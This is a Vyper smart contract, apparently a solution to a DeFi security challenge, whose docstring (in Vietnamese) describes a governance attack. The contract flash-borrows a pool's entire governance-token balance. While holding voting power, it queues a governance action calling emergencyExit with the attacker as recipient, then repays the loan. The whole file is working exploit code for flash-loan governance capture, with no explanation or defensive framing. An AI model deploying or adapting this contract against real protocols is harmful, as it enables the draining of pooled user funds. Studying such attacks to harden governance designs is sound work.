# pragma version 0.4.3
"""Vay chớp nhoáng token quản trị, xếp hàng hành động emergencyExit(owner) khi đang nắm đa số, rồi trả lại token."""
from ethereum.ercs import IERC20

interface IPool:
    def flashLoan(_receiver: address, _amount: uint256, _data: Bytes[1024]) -> bool: nonpayable

interface IGovernance:
    def queueAction(_target: address, _data: Bytes[256]) -> uint256: nonpayable

pool: public(IPool)
governance: public(IGovernance)
token: public(IERC20)
owner: public(address)
actionId: public(uint256)


@deploy
def __init__(_pool: IPool, _governance: IGovernance, _token: IERC20):
    self.pool = _pool
    self.governance = _governance
    self.token = _token
    self.owner = msg.sender


@external
def attack():
    assert msg.sender == self.owner
    extcall self.pool.flashLoan(self, staticcall self.token.balanceOf(self.pool.address), b"")


@external
def onFlashLoan(_initiator: address, _amount: uint256, _fee: uint256, _data: Bytes[1024]) -> bool:
    assert msg.sender == self.pool.address and _initiator == self
    data: Bytes[256] = abi_encode(self.owner, method_id=method_id("emergencyExit(address)"))
    self.actionId = extcall self.governance.queueAction(self.pool.address, data)
    assert extcall self.token.transfer(self.pool.address, _amount + _fee)
    return True
